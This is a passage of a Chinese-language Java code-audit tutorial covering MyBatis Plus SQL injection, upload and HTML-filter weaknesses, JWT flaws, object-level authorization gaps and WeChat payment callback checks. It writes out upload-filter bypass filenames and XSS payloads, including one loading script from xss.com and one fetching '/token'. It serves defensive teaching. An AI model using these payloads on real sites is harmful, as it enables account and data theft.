- 是否存在用户可控路径？
- 是否做了白名单校验？
- 是否限制了可选字段范围？

因为这类地方，本质上已经脱离了“普通参数化”能够保护的范围。

>另一点很值得一说的是， C# 和 Java 的相似之处很高，springboot 和 .net 项目也有可以知识迁移的地方。这意味着，它们的审计思想也是一定程度上互通的。


**(2) Mybatis Plus**

SQL风险相对更少但值得注意：

**① Wrapper 条件拼接不当**

一般情况下，像下面这种写法是安全的：
```java
LambdaQueryWrapper<User> wrapper = new LambdaQueryWrapper<>();
wrapper.eq(User::getId, id);
userMapper.selectList(wrapper);
```

这是因为`eq()`中的参数会作为预编译参数处理，不会直接拼接进 SQL。
但如果开发者错误地把用户输入当作 SQL 片段使用，就可能出现风险。例如：
```java
QueryWrapper<User> wrapper = new QueryWrapper<>();
wrapper.last("limit " + userInput);
userMapper.selectList(wrapper);
```

`last()`的内容会被直接拼接到 SQL 语句末尾，不会进行参数预编译。
如果`userInput`可控，则可能带来 SQL 注入问题。

**② 使用`apply()`、`inSql()`、`exists()`等方法时直接拼接参数**

MyBatis Plus 提供了一些用于拼接原生 SQL 片段的方法，这些方法在审计中应重点关注：
- `last()`
- `apply()`
- `inSql()`
- `notInSql()`
- `exists()`
- `notExists()`

例如下面的写法就存在风险：

```java
QueryWrapper<User> wrapper = new QueryWrapper<>();
wrapper.apply("date_format(create_time,'%Y-%m-%d') = '" + userInput + "'");
userMapper.selectList(wrapper);
```

**③ 动态条件可能带来的逻辑绕过问题**

除了传统意义上的 SQL 注入外，MyBatis Plus 还需要关注一种比较常见的问题：动态条件控制不严，导致查询逻辑被绕过。

```java
LambdaQueryWrapper<User> wrapper = new LambdaQueryWrapper<>();
wrapper.eq(User::getStatus, 1);

if (StringUtils.isNotBlank(name)) {
    wrapper.like(User::getName, name);
}
```
这种写法本身不一定会导致 SQL 注入，但如果业务中过于依赖前端传参控制查询条件，就可能出现：
- 原本应限制的数据范围被放宽
- 某些查询条件缺失后返回全部数据
- 通过构造特殊参数绕过业务过滤逻辑

**④ 与 MyBatis 混用时，手写 SQL 仍然存在 ${} 风险**

这一点参考（1）的部分


**(3) 预编译**

一个误区是使用了预编译就一定没有SQL注入的风险，原因在于一些开发者可能误用预编译，导致为预编译

```java
            String sql = "update book set book_id='"+val1+"', "
                    + "stock='"+val2+"' where book_id='"+val1+"'";
            ps = con.prepareStatement(sql);
```

在这个案例之中，虽然使用了`prepaStatement`，但是sql语句本身还是拼接的。

安全的使用是
```java
        String sql = "select * from student where student_id=?";
        try {
            ps = con.prepareStatement(sql);
            ps.setString(1, txtsid.getText());
            rs = ps.executeQuery();
```

### 3.5 工具类（文件上传 / HTML过滤 / JWT等）

在这一步里，我来举几个开源教学项目之中最常出现的漏洞。分析存在漏洞的写法和安全的写法（或说修复方案）


#### 3.5.1 文件上传

这是一个基于阿里OSS的文件上传工具类，观察这个代码，问题在哪里？

```java

@Data
@AllArgsConstructor
@Slf4j
public class AliOssUtil {

    private String endpoint;
    private String accessKeyId;
    private String accessKeySecret;
    private String bucketName;

    /**
     * 文件上传
     *
     * @param bytes
     * @param objectName
     * @return
     */
    public String upload(byte[] bytes, String objectName) {

        // 创建OSSClient实例。
        OSS ossClient = new OSSClientBuilder().build(endpoint, accessKeyId, accessKeySecret);

        try {
            // 创建PutObject请求。
            ossClient.putObject(bucketName, objectName, new ByteArrayInputStream(bytes));
        } catch (OSSException oe) {
            System.out.println("Caught an OSSException, which means your request made it to OSS, "
                    + "but was rejected with an error response for some reason.");
            System.out.println("Error Message:" + oe.getErrorMessage());
            System.out.println("Error Code:" + oe.getErrorCode());
            System.out.println("Request ID:" + oe.getRequestId());
            System.out.println("Host ID:" + oe.getHostId());
        } catch (ClientException ce) {
            System.out.println("Caught an ClientException, which means the client encountered "
                    + "a serious internal problem while trying to communicate with OSS, "
                    + "such as not being able to access the network.");
            System.out.println("Error Message:" + ce.getMessage());
        } finally {
            if (ossClient != null) {
                ossClient.shutdown();
            }
        }

        //文件访问路径规则 https://BucketName.Endpoint/ObjectName
        StringBuilder stringBuilder = new StringBuilder("https://");
        stringBuilder
                .append(bucketName)
                .append(".")
                .append(endpoint)
                .append("/")
                .append(objectName);

        log.info("文件上传到:{}", stringBuilder.toString());

        return stringBuilder.toString();
    }
}
```

很显然，这个工具类仅完成了一件事，就是文件上传。

❓️ 它有没有做什么？
- 判断文件的类型 
- 限制文件大小 
- 校验文件内容 
- 对文件名（objectName）进行过滤或规范化 

也就是说，这个工具类本身是一个**纯功能实现**，而不是一个**安全实现**。

🔎 这意味着什么？

如果上层（controller）没有做额外校验，那么用户可以上传任意内容：
- 可执行脚本文件（如 `.jsp`、`.html` 等）
- 带有恶意内容的文件（如 XSS payload）
- 超大文件（造成存储或带宽消耗）

此外，`objectName` 由外部传入且未经过处理，也可能带来一些问题，例如：
- 覆盖已有文件
- 构造特殊路径（如目录穿越风格的命名）
- 通过文件名直接影响访问 URL

**另一个，关键问题是，这个工具类，本身是否有漏洞吗？是否会形成攻击链？**

这取决于后续在controller / service层，它是怎样被提供给用户的。

即后续需要重点关注：
- **什么权限的用户可以调用该功能？**
  - 一个比较危险的思路是，将后台操作者默认视为“可信对象”，认为只要工具类不直接暴露给普通用户，即使实现不安全也是可以接受的
  - 实际上，即便只对后台开放，这类不安全的工具能力依然应该被修复，因为一旦发生越权或账号被利用，风险会被进一步放大
- **调用处是否进行了文件上传校验？**
  - 通常来说，即使在 controller / service 层根据业务需求存在不同的校验逻辑，在 utils 层也应具备一些基础的通用防护（如文件大小限制、文件名规范化等）
  - 如果 utils 层完全没有任何限制，那么很可能上层也没有进行严格校验，这种情况需要重点关注
- **上传后的文件是否可以被直接访问？**
  - 在一些常见的小项目中（如用户头像、商品图片等场景），上传后的文件往往可以通过 URL 直接访问
  - 如果上传内容未经过校验，这将可能导致 XSS，甚至在特定情况下形成进一步的攻击链（如结合前端渲染问题）


❓️ **又一个问题，写了过滤就一定安全吗？**

并非如此。做过渗透的小伙伴会知道，一些文件上传漏洞，恰恰就来源于——**“看起来做了过滤，但实际上过滤不充分”**。

下面是几个常见的错误示例：

**① 只通过后缀判断文件类型**
```java
if (!fileName.endsWith(".jpg")) {
    throw new RuntimeException("只允许上传jpg图片");
}
````
- 可以通过双后缀绕过：`shell.jsp.jpg`
- 或大小写绕过：`shell.JPG`

👉 本质问题：仅依赖字符串判断，不可靠

**② 简单黑名单过滤**
```java
if (fileName.contains(".jsp") || fileName.contains(".php")) {
    throw new RuntimeException("非法文件");
}
```
- 依旧可以绕过：
  - `shell.jsp;.jpg`
  - `shell.jsp%00.jpg`
  - `shell.jsp .jpg`

👉 黑名单永远不完整

**③ 只校验 Content-Type**
```java
if (!file.getContentType().equals("image/jpeg")) {
    throw new RuntimeException("只允许上传图片");
}
```
- Content-Type 可被伪造（例如使用burp suite篡改报文）
- 攻击者可以上传任意文件并伪装为图片

👉 本质：信任客户端数据
>题外话，尝试使用burp suite拦截报文并修改，可以帮助我们更好的理解，哪些前端数据不可信，为什么不可信

**④ 只检查文件头（但不完整）**
```java
byte[] bytes = file.getBytes();
if (bytes[0] != (byte)0xFF || bytes[1] != (byte)0xD8) {
    throw new RuntimeException("非法图片");
}
```
- 只检查前几个字节，可以构造“图片马”
- 后面仍然可以嵌入恶意代码

**⑤ 文件名未规范化**
```java
ossUtil.upload(fileBytes, fileName);
```
- 攻击者可控 `fileName`
- 可能导致：
  - 覆盖文件
  - 构造特殊路径
  - 注入恶意URL

📚 值得注意的是，大多数初学者自行编写的过滤逻辑往往并不可靠。

在实际开发中，更推荐使用经过验证的成熟安全库来完成相关功能，例如：
- 文件类型检测：
  - `Apache Tika`（基于文件内容识别类型）
  - `java.nio.file.Files.probeContentType()`
- 文件上传安全处理：
  - Spring 提供的 `MultipartFile` 配合服务端校验
  - 结合白名单策略（允许的类型、大小等）

在此基础上，仅针对具体业务需求进行必要的定制，而不是从零开始自行实现过滤逻辑。

同时，即使使用成熟库，也应关注其使用方式是否正确，并结合实际场景进行审计。

#### 3.5.2 HTML 过滤工具类

本质上，这一类问题与文件上传类似，甚至可以类比密码算法的设计原则：

👉 **涉及复杂规则的安全处理，应尽量使用经过验证的成熟实现，而不是自行编写（哪怕是AI写也不建议，AI只建议基于专业库写补充规则）。**

在实际项目中，HTML 过滤通常存在以下三种情况：
- **完全没有过滤机制**
  - 这种情况下，需要重点关注 controller / service 层是否存在富文本相关功能（如评论、文章等），这些场景是 XSS 的高发区域
  - 如果项目中没有涉及富文本，相对问题不大；如果存在，则需要进一步结合前端渲染方式一起分析
- **手写过滤规则**
  - 这种情况通常风险较高
  - 常见问题包括：规则不完整、正则误用、未考虑绕过方式等
  - 在审计时，可以将过滤逻辑交给大模型或工具辅助分析，快速定位潜在绕过点
- **使用专业库或函数**
  - 相对安全，但仍需关注是否存在误用
  - 例如：配置不当、过滤策略过宽，或与业务逻辑存在冲突

这里我也从简单到复杂，举几个手写HTML过滤规则被绕过的例子

**① 只过滤 `<script>` 标签**
```java
content = content.replaceAll("<script>", "");
content = content.replaceAll("</script>", "");
```
绕过方式：
```html
<ScRiPt>alert(1)</ScRiPt>
<script src=//xss.com></script>
<img src=x onerror=alert(1)>
```
问题：
- 大小写绕过
- 只过滤 script，忽略其他可执行标签

**② 使用简单正则删除标签**
```java
content = content.replaceAll("<.*?>", "");
```
绕过方式：
```html
<<script>alert(1)//<</script>
<scr<script>ipt>alert(1)</scr</script>ipt>
```
问题：
- 正则无法正确解析嵌套HTML结构
- 很容易被构造绕过

**③ 只过滤关键字（黑名单）**
```java
if (content.contains("script")) {
    throw new RuntimeException("非法内容");
}
```
绕过方式：
```html
<scriPt>alert(1)</scriPt>
<svg onload=alert(1)>
<iframe src=javascript:alert(1)>
```
问题：
- 黑名单不完整
- HTML执行方式远不止 script

**④ 只过滤事件属性（但不全面）**
```java
content = content.replaceAll("onerror", "");
content = content.replaceAll("onload", "");
```
绕过方式：
```html
<img src=x oNerror=alert(1)>
<svg oNlOad=alert(1)>
```
问题：
- 大小写绕过
- 事件种类很多（onclick、onmouseover 等）


还有很多，比如错误过滤 javascript 协议，远不止这些。博客里所写的这些，并不是需要你逐条对照着看，只是讲解为什么过滤了也不行。
真正审计的时候，还是推荐AI辅助来判断这一部分规则。

一个复杂的例子是这样的。
```java
public class HTMLUtil {

    /**
     * 删除文章内的markdown
     *
     * @param source 需要过滤的文本
     * @return 过滤后的内容
     */
    public static String deleteArticleTag(String source) {
        //删除HTML和markdown标签
        source = source.replaceAll("!\\[\\]\\((.*?)\\)", "").replaceAll("<[^>]+>", "");
        return deleteTag(source);
    }

    /**
     * 删除评论内容标签
     *
     * @param source 需要进行剔除HTML的文本
     * @return 过滤后的内容
     */
    public static String deleteCommentTag(String source) {
        //保留图片标签
        source = source.replaceAll("(?!<(img).*?>)<.*?>", "");
        return deleteTag(source);
    }

    /**
     * 删除标签
     *
     * @param source 文本
     * @return 过滤后的文本
     */
    private static String deleteTag(String source) {
        //删除转义字符
        source = source.replaceAll("&.{2,6}?;", "");
        //删除script标签
        source = source.replaceAll("<[\\s]*?script[^>]*?>[\\s\\S]*?<[\\s]*?\\/[\\s]*?script[\\s]*?>", "");
        //删除style标签
        source = source.replaceAll("<[\\s]*?style[^>]*?>[\\s\\S]*?<[\\s]*?\\/[\\s]*?style[\\s]*?>", "");
        return source;
    }
}
```
❓️ 逐条比对去分析它？寻找绕过的可能？

这是一件很复杂的事情，有些时候，开发者写的奇奇怪怪的过滤规则远不止这些。一条一条地去看正则是低效率的。
当然，正则过滤其实本身就是一个信号——HTML不适合正则过滤，这意味着，使用正则过滤，很可能是不充分的。

>PS:从编译原理的角度来说，HTML 属于包含嵌套结构的上下文无关文法，而正则表达式只能处理线性的正则文法。
> 用低维的工具去解析高维的结构，在数学模型上就注定了会有无数的绕过漏洞。

这个例子很显然看似过滤充分，但有许多绕过的可能：
- `<scr<script>ipt>alert(1)</scr</script>ipt>`
- `<<script>alert(1)//<</script>`
- `<img src=x onerror=alert(1)>`
- `<img src=1 onerror=fetch('/token')>`
- `&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;`
- `<scr![]()ipt>alert(1)</script>`
- ...

在AI赋能的语义下，攻击者可以在短时间低成本内构造出大量的绕过方案。当然，你也可以通过AI辅助，分析出大量绕过的可能。

👉 这个例子问题的本质在于：
- 使用正则表达式处理 HTML（不可行）
- 过滤顺序不合理（先删标签再删 script）
- 仅关注标签，忽略属性（如 onerror）
- 错误处理 HTML 实体（删除而非解析）
- 黑名单策略不完整

最后，推荐的方案是：
- `OWASP Java HTML Sanitizer`
- `jsoup.clean()`
- `DOMPurify`（前端）


#### 3.5.3 JwtUtil工具类

这是一个典型的JwtUtil，观察这个代码，问题在哪里？

```java
public class JwtUtil {

    private static final String KEY = "itheima";

    //接收业务数据,生成token并返回
    public static String genToken(Map<String, Object> claims) {
        return JWT.create()
                .withClaim("claims", claims)
                .withExpiresAt(new Date(System.currentTimeMillis() + 1000 * 60 * 60 * 12))
                .sign(Algorithm.HMAC256(KEY));
    }

    //接收token,验证token,并返回业务数据
    public static Map<String, Object> parseToken(String token) {
        return JWT.require(Algorithm.HMAC256(KEY))
                .build()
                .verify(token)
                .getClaim("claims")
                .asMap();
    }
}
```
首先，这段代码完成了两个功能：
- 生成 Token
- 校验 Token 并解析数据

❓️ 从功能上来说是完整的，但它有没有做什么？
- 密钥是否安全？
- 是否支持密钥管理（如动态配置、轮换）
- 是否区分不同 Token 类型（如用户 / 管理员）
- 是否考虑 Token 失效控制（如主动失效、黑名单）

**问题一：密钥硬编码**
```java
private static final String KEY = "itheima";
````
- 密钥直接写死在代码中，一旦源码泄露（如开源项目或代码外泄），攻击者可以自行伪造合法 Token
- 密钥强度较低（弱密钥），存在被猜测或暴力破解的风险
- （考虑到这是一个教学项目，这种写法可以理解，但在生产环境中，应使用高强度密钥，并通过配置或密钥管理系统进行管理，一般建议不少于 32 位）

**问题二：Token 内容被完全信任**

```java
.withClaim("claims", claims)
```

- Token 中的业务数据被直接信任使用，但实际上诸如用户 ID、角色等关键字段，仍应在服务端进行校验（如结合数据库）
- 一旦 KEY 泄露，攻击者可以随意构造 claims，从而伪造身份

例如：

```json
{
  "userId": 1,
  "role": "admin"
}
```

👉 如果后端直接基于这些字段进行权限判断，将导致严重的权限绕过问题

**问题三：缺乏额外校验机制**

```java
JWT.require(Algorithm.HMAC256(KEY)).build().verify(token)
```

- 未校验 `issuer`（签发者）
- 未校验 `audience`（受众）
- 未对 Token 类型进行区分（如用户 / 管理员）

这通常指向两种情况：

- 一是系统仅设计了单一角色，这在大多数实际业务中是不合理的，也往往意味着权限模型设计存在缺陷
- 二是系统存在多角色，但共用同一套 Token 机制，这种情况下更容易出现角色之间的越权问题

**问题四：Token 无法主动失效**

```java
.withExpiresAt(...)
```

- 仅依赖过期时间（如 12 小时）控制 Token 生命周期
- 无法支持：
  - 用户主动登出
  - 用户被封禁后立即失效

👉 一旦 Token 泄露，在有效期内将持续可用

**问题五：缺乏上下文绑定**

Token 中未绑定任何上下文信息，例如：`IP`、`User-Agent`、设备标识等

- 一旦 Token 被窃取，可以在任意环境中复用
- 如果前端将 Token 存储在 Cookie 中，且后端缺乏 CSRF 防护机制，还可能放大 CSRF 攻击风险


另外值得注意的一点是，这些审计和判断，是经验性的，并非绝对性的。这是因为不同的开发者，不同的公司，开发风格不同。

举个例子:
```java
public class JwtUtil {
    /**
     * 生成jwt
     * 使用Hs256算法, 私匙使用固定秘钥
     *
     * @param secretKey jwt秘钥
     * @param ttlMillis jwt过期时间(毫秒)
     * @param claims    设置的信息
     * @return
     */
    public static String createJWT(String secretKey, long ttlMillis, Map<String, Object> claims) {
        // 指定签名的时候使用的签名算法，也就是header那部分
        SignatureAlgorithm signatureAlgorithm = SignatureAlgorithm.HS256;

        // 生成JWT的时间
        long expMillis = System.currentTimeMillis() + ttlMillis;
        Date exp = new Date(expMillis);

        // 设置jwt的body
        JwtBuilder builder = Jwts.builder()
                // 如果有私有声明，一定要先设置这个自己创建的私有的声明，这个是给builder的claim赋值，一旦写在标准的声明赋值之后，就是覆盖了那些标准的声明的
                .setClaims(claims)
                // 设置签名使用的签名算法和签名使用的秘钥
                .signWith(signatureAlgorithm, secretKey.getBytes(StandardCharsets.UTF_8))
                // 设置过期时间
                .setExpiration(exp);

        return builder.compact();
    }

    /**
     * Token解密
     *
     * @param secretKey jwt秘钥 此秘钥一定要保留好在服务端, 不能暴露出去, 否则sign就可以被伪造, 如果对接多个客户端建议改造成多个
     * @param token     加密后的token
     * @return
     */
    public static Claims parseJWT(String secretKey, String token) {
        // 得到DefaultJwtParser
        Claims claims = Jwts.parser()
                // 设置签名的秘钥
                .setSigningKey(secretKey.getBytes(StandardCharsets.UTF_8))
                // 设置需要解析的jwt
                .parseClaimsJws(token).getBody();
        return claims;
    }

}

```

❓️ 这段代码也和当一段出现了同样多的问题吗？

⭐ 绝大多数是的。但是有两点没有，这个项目之中，
- 一是，可以看见的是密钥没有硬编码
- 二是，是做了不同角色的区分。

❓️ 为什么第二点，这段代码里面没有？

✳️ 因为被开发者放到拦截器里面去了。因此具体的，看有关JWT的设计，我们有时候还需要关注一下拦截器，过滤器，甚至是切面（AOP）。
仅根据一个包，或者一层就下定论，有些时候容易误判。
```java
@Component
@Slf4j
public class JwtTokenAdminInterceptor implements HandlerInterceptor {

    @Autowired
    private JwtProperties jwtProperties;

    /**
     * 校验jwt
     *
     * @param request
     * @param response
     * @param handler
     * @return
     * @throws Exception
     */
    @Override
    public boolean preHandle(HttpServletRequest request, HttpServletResponse response, Object handler)
            throws Exception {
        // 判断当前拦截到的是Controller的方法还是其他资源
        if (!(handler instanceof HandlerMethod)) {
            // 当前拦截到的不是动态方法，直接放行
            return true;
        }

        // 1、从请求头中获取令牌
        String token = request.getHeader(jwtProperties.getAdminTokenName());

        // 2、校验令牌
        try {
            log.info("jwt校验:{}", token);
            Claims claims = JwtUtil.parseJWT(jwtProperties.getAdminSecretKey(), token);
            Long empId = Long.valueOf(claims.get(JwtClaimsConstant.EMP_ID).toString());
            BaseContext.setCurrentId(empId);
            // 3、通过，放行
            return true;
        } catch (Exception ex) {
            // 4、不通过，响应401状态码
            response.setStatus(401);
            return false;
        }
    }
}
```

#### 3.5.4 其他常见的工具类

- **加密工具类**  
  一些初学者会将加密相关逻辑直接封装在 utils 中，这一部分需要重点关注算法的选择与使用方式。

  - 是否使用了不安全的哈希算法（如 MD5、SHA1）
  - 是否存在明文存储敏感信息的情况
  - 是否正确使用了加盐（salt）机制

  👉 对于需要持久化存储的敏感信息（如密码），通常建议使用更安全的哈希算法，例如：`bcrypt`、`scrypt`、`argon2` 等

  👉 在条件允许的情况下，可以进一步引入“胡椒（pepper）”机制，提高整体安全性

- **支付工具类**  
  这类工具通常直接涉及资金与核心业务安全，其重要性不言而喻。

  常见需要关注的问题包括：

  - 是否校验支付金额（是否由服务端计算，而非信任前端）
  - 是否验证订单状态（防止重复支付、越权支付）
  - 是否校验回调来源（防止伪造支付回调）

  👉 由于这一部分涉及业务逻辑较多，后续会单独作为一节进行分析

- **HTTP 请求工具类（如调用第三方接口）**  
  一些项目会封装 HTTP 请求工具（如基于 `HttpClient`、`RestTemplate`、`OkHttp`），用于调用外部接口。

  需要关注：

  - 请求 URL 是否可控（可能导致 SSRF）
  - 是否限制访问内网地址（如 127.0.0.1、169.254.169.254 等）
  - 是否存在重定向跟随问题

  👉 如果 URL 来源于用户输入且未做限制，可能形成 SSRF 漏洞

- **验证码 / 随机数工具类**  
  常用于登录、注册、找回密码等场景。

  需要关注：

  - 是否使用安全的随机数生成器（如 `SecureRandom`）
  - 是否存在可预测的验证码（如时间戳、简单递增）
  - 验证码是否有过期时间与次数限制

  👉 弱随机数或无校验机制，可能导致验证码被爆破或预测

- **ID 生成工具类（如雪花算法等）**  
  用于生成订单号、用户ID等。

  需要关注：
  - ID 是否可预测（如自增ID）
  - 是否被直接用于权限判断（如通过ID访问资源）

  👉 如果 ID 可预测，可能导致数据枚举或越权访问

- **日期 / 时间工具类**  
  常用于订单、活动、权限控制等场景。

  需要关注：
  - 是否依赖客户端时间
  - 是否存在时间判断逻辑错误（如过期判断不严格）

  👉 可能影响权限控制或业务逻辑（如提前/延后执行）

- **日志工具类（或日志封装）**  
  一些项目会对日志进行统一封装。

  需要关注：
  - 是否记录敏感信息（如密码、Token）
  - 是否存在日志注入问题（如未过滤用户输入）

  👉 日志往往被忽略，但一旦泄露，影响范围较大


>总体来说，这些工具类的共同特点是：
>**它们本身不一定直接产生漏洞，但会影响系统是否具备某种“可被利用的能力”。**

>对于一些值得细讲的工具类，之后我找到好的样例后，会在这一小节之中进行拓展。也欢迎各位大佬提供一些有趣的样例。 

### 3.6 Controller 层业务审计（用户可访问的接口入口）

🚧 施工中

#### 3.6.1 水平越权

首先我们来看什么是水平越权。举个简单的例子，在外卖场景下，小明只能访问自己的订单，这显然是正常逻辑；但如果小明能够访问小红的订单，那么这里就出现了水平越权。

这种问题究竟是怎么出现的？很多人会以为，需要通过某种“非常炫酷”的漏洞利用技巧，才能做到水平越权。

事实上并没有那么复杂。绝大多数情况下，这类漏洞只是因为开发者没有明确区分鉴别（Authentication）和授权（Authorization）导致。

下面看一个典型例子。用户登录点单系统后，系统会对 JWT 进行校验，然后用户查看自己的订单详情：

```java
/**
 * 查询订单详情
 *
 * @param id
 * @return
 */
@GetMapping("/orderDetail/{id}")
public Result<OrderVO> details(@PathVariable("id") Long id) {
    OrderVO orderVO = orderService.details(id);
    return Result.success(orderVO);
}
```

```java
/**
 * 查询订单详情
 *
 * @param id
 * @return
 */
public OrderVO details(Long id) {
    // 根据id查询订单
    Orders orders = orderMapper.getById(id);

    // 查询该订单对应的菜品/套餐明细
    List<OrderDetail> orderDetailList = orderDetailMapper.getByOrderId(orders.getId());
  ...
```

问题出在哪里？

乍一看似乎没有任何问题。

用户已经登录，JWT 也完成了校验，这说明访问者确实是一个合法用户；合法用户访问合法订单，好像逻辑完全正确。

但问题在于：这个订单真的属于当前用户吗？

如果我使用一个合法用户 A 的身份，去访问另一个合法用户 B 的订单 B，这段逻辑能够阻止吗？WAF 或其他安全设备能够拦截吗？

很显然，不能。

因为这里仅仅完成了“身份是否合法”的鉴别，却没有完成“资源是否属于该身份”的授权校验。

那这个问题严重吗？

如果只是看看别人今天吃了什么，好像问题不算特别大。

PS：实际上，这类问题依然严重，本质上属于用户数据泄露风险，可能违反数据保护或合规要求，即便表面看似只是“查看他人订单”，也可能涉及隐私侵权或法律合规问题。

但换一个业务场景，问题立刻就会变得非常严重。

例如地址簿：

```java
@GetMapping("/{id}")
public Result<AddressBook> getById(@PathVariable Long id) {
    AddressBook addressBook = addressBookService.getById(id);
    return Result.success(addressBook);
}
```

```java
/**
 * 根据id查询
 *
 * @param id
 * @return
 */
public AddressBook getById(Long id) {
    AddressBook addressBook = addressBookMapper.getById(id);
    return addressBook;
}
```

在正常逻辑下，用户查看自己的地址簿当然没有问题；但由于业务逻辑没有校验该地址簿是否属于当前用户，于是任何人都可以遍历访问其他用户的地址信息。

于是就会出现一个非常荒诞的场景：系统明明没有 SQL 注入（SQLi），但攻击者却依然能够通过 ID 遍历的方式，对敏感数据进行“脱库”。

而且，如果攻击者稍微谨慎一点，比如更换代理、控制请求频率，那么系统甚至可能在很长时间内都无法发现异常；前提还是对方真的有人在维护防火墙，而不是完全依赖自动化策略。

还有别的危险场景吗？

当然有。

例如，我们可以“友善”地替别人催单：

```java
/**
 * 用户催单
 *
 * @param id
 * @return
 */
@GetMapping("/reminder/{id}")
public Result<String> reminder(@PathVariable("id") Long id) {
    orderService.reminder(id);
    return Result.success();
}
```

```java
/**
 * 用户催单
 *
 * @param id
 */
public void reminder(Long id) {
    // 查询订单是否存在
    Orders orders = orderMapper.getById(id);
    if (orders == null) {
        throw new OrderBusinessException(MessageConstant.ORDER_NOT_FOUND);
    }

    // 基于WebSocket实现催单
    Map<String, Object> map = new HashMap<>();
    map.put("type", 2);// 2代表用户催单
    map.put("orderId", id);
    map.put("content", "订单号：" + orders.getNumber());
    webSocketServer.sendToAllClient(JSON.toJSONString(map));
}
```

甚至可以随心所欲地取消别人的订单，别吃了减肥：

```java
/**
 * 用户取消订单
 *
 * @return
 */
@PutMapping("/cancel/{id}")
public Result<String> cancel(@PathVariable("id") Long id) throws Exception {
    orderService.userCancelById(id);
    return Result.success();
}
```

```java
/**
 * 取消订单
 *
 * @param ordersCancelDTO
 */
public void cancel(OrdersCancelDTO ordersCancelDTO) throws Exception {
    // 根据id查询订单
    Orders ordersDB = orderMapper.getById(ordersCancelDTO.getId());

    // 支付状态
    Integer payStatus = ordersDB.getPayStatus();
    if (payStatus == 1) {
        // 用户已支付，需要退款
      ...
    }

    // 管理端取消订单需要退款，根据订单id更新订单状态、取消原因、取消时间
    Orders orders = new Orders();
    orders.setId(ordersCancelDTO.getId());
    orders.setStatus(Orders.CANCELLED);
    orders.setCancelReason(ordersCancelDTO.getCancelReason());
    orders.setCancelTime(LocalDateTime.now());
    orderMapper.update(orders);
}
```

So, why did it happen?

正如前面所说，本质原因在于开发者混淆了鉴别（Authentication）与授权（Authorization）。

这两个词虽然看起来很像，但实际含义完全不同。

在很多开发者的理解里：

“我已经做了登录校验，所以这是合法用户；既然是合法用户，那自然就可以访问资源。”

于是就产生了这种典型的对象级访问越权（Broken Object Level Authorization，BOLA）。

通常情况下，像 insert 新记录这类操作，开发者一般还会记得从 ThreadLocal 中取出当前用户的 UserId（通常是在 JWT 校验完成后写入的），因此问题不大。

——毕竟这种场景下，如果不传 UserId，数据甚至都插不进去。

但在 update、delete、select 这类场景中，很多开发者往往只根据资源 ID 操作数据，而不会继续校验“该资源是否属于当前用户”，于是就出现了上面这种“只校验 productId，不校验 userId”的问题。

正确的逻辑应该是：

```sql
select * 
from product_table 
where userid = #{userid} 
  and productid = #{productid};
```

而不是：

```sql
select * 
from product_table 
where productid = #{productid};
```

这个问题的根源在于，开发者默认用户都是乖乖点前端 UI 上的按钮，比如查看自己的订单，然后前端自然会发回合法订单数据。后端虽然打着“永远不相信前端”的旗号，但实际上这份不信任大多只针对用户 ID，而对 product ID 却心存侥幸——觉得用户不可能修改它，毕竟界面上根本没有输入框。而Burp suite告诉他们，其实我们不需要输入框。

#### 3.6.2 垂直越权




#### 3.6.x 微信支付回调

支付回调，并不能够简单地当做一个回调接口来看待，而是要当做一个资金链路状态来看待。
在这一小节里面，我们以微信支付回调为例子进行分析。

PS：很显然，直接跟钱有关的业务逻辑，肯定是非常重要的。

❓️ 首先，我们清楚一个问题，微信支付回调是在干什么。

>即：微信发来一条通知，告诉你（商家），这笔订单已经被支付了，于是你的系统对应的修改订单状态为被支付了。比如用户付钱了，我们可以发货/送餐了。

⚠️ 这里有一个关键点：不是“收到回调就更新状态”，而是“校验通过后再更新状态”。

因此问题就很显然，我们得回答几个问题：

- 🤔发过来这条消息的人，是微信吗？——系统有没有给别人伪造这条消息的可能？有没有可能是支付宝，是银行发回的回调？
- 🤔微信发来的这条消息，支付结果到底是什么？ ——是成功还是失败？系统有没有对返回状态做严格校验？
- 🤔这个支付结果，是属于我这个商户的吗？——appid、mchid 是否匹配？有没有可能是其他商户的数据被重放？
- 🤔支付金额是否正确？ ——我 15 RMB 的商品，实际到账是否也是 15 RMB，而不是 0.1 RMB？
- 🤔幂等做好了没有？——同一笔支付回调多次通知时，系统是否只会处理一次？我重放这个报文，让商家发一百个🍔给我吃？

PS：回调本质 = 不可信输入 + 资金状态变更入口


因此正常的逻辑（伪码），至少要是这个样子的

```java
@PostMapping("/pay/wechat/notify")
public ResponseEntity<String> notify(HttpServletRequest request) {
    String body = readRawBody(request);

    try {
        // ==============================
        // ❓问题1：发消息的人，真的是微信吗？
        // ==============================
        // 1. 验证通知真实性（签名 + 平台证书）
        NotifyMeta meta = notifyVerifier.verify(request, body);

        // ==============================
        // 解密核心数据
        // ==============================
        WechatPayNotifyData notifyData = notifyDecryptor.decrypt(body);

        // ==============================
        // ❓问题2：支付结果到底是什么？
        // ==============================
        if (!"TRANSACTION.SUCCESS".equals(notifyData.getEventType())) {
            return fail();
        }
        if (!"SUCCESS".equals(notifyData.getTradeState())) {
            return fail();
        }

        // ==============================
        // ❓问题3：是不是我的订单？（商户校验）
        // ==============================
        if (!config.getMchId().equals(notifyData.getMchId())) {
            log.warn("mchid not match");
            return fail();
        }
        if (!config.getAppId().equals(notifyData.getAppId())) {
            log.warn("appid not match");
            return fail();
        }

        // ==============================
        // 查询本地订单（避免信任外部数据）
        // ==============================
        Order order = orderService.getByOrderNo(notifyData.getOutTradeNo());
        if (order == null) {
            log.error("order not exist, outTradeNo={}", notifyData.getOutTradeNo());
            return fail();
        }

        // ==============================
        // ❓问题4：金额是否正确？
        // ==============================
        if (!order.getAmount().equals(notifyData.getAmount().getTotal())) {
            log.error("amount not match, orderAmount={}, notifyAmount={}",
                    order.getAmount(), notifyData.getAmount().getTotal());
            return fail();
        }

        // ==============================
        // ❓问题5：幂等处理（防重复回调）
        // ==============================
        // 推荐：在 service 层通过状态机 or 唯一约束保证幂等
        paymentNotifyService.handleWechatPaySuccess(order, notifyData);

        // ==============================
        // 告知微信处理成功
        // ==============================
        return success();

    } catch (RepeatNotifyProcessedException e) {
        // 幂等：已处理过，直接返回成功（非常关键）
        return success();

    } catch (Exception e) {
        log.error("wechat pay notify handle failed", e);
        return fail();
    }
}
```

因此，对照上面的结构，如果存在缺失的验证逻辑，就会产生对应的安全问题。

❓️ 有了上述的结构就一定安全？

当然不是的。

进而我们再看其中的细节，主要看验签的部分（其他的部分，和一般业务逻辑的审计具有相似之处，这里就不再多说了）

我们重复一遍，验签在干的事情，就是验证发来这条消息的人是微信，而不是其他的，意料之外的人。

首先
```
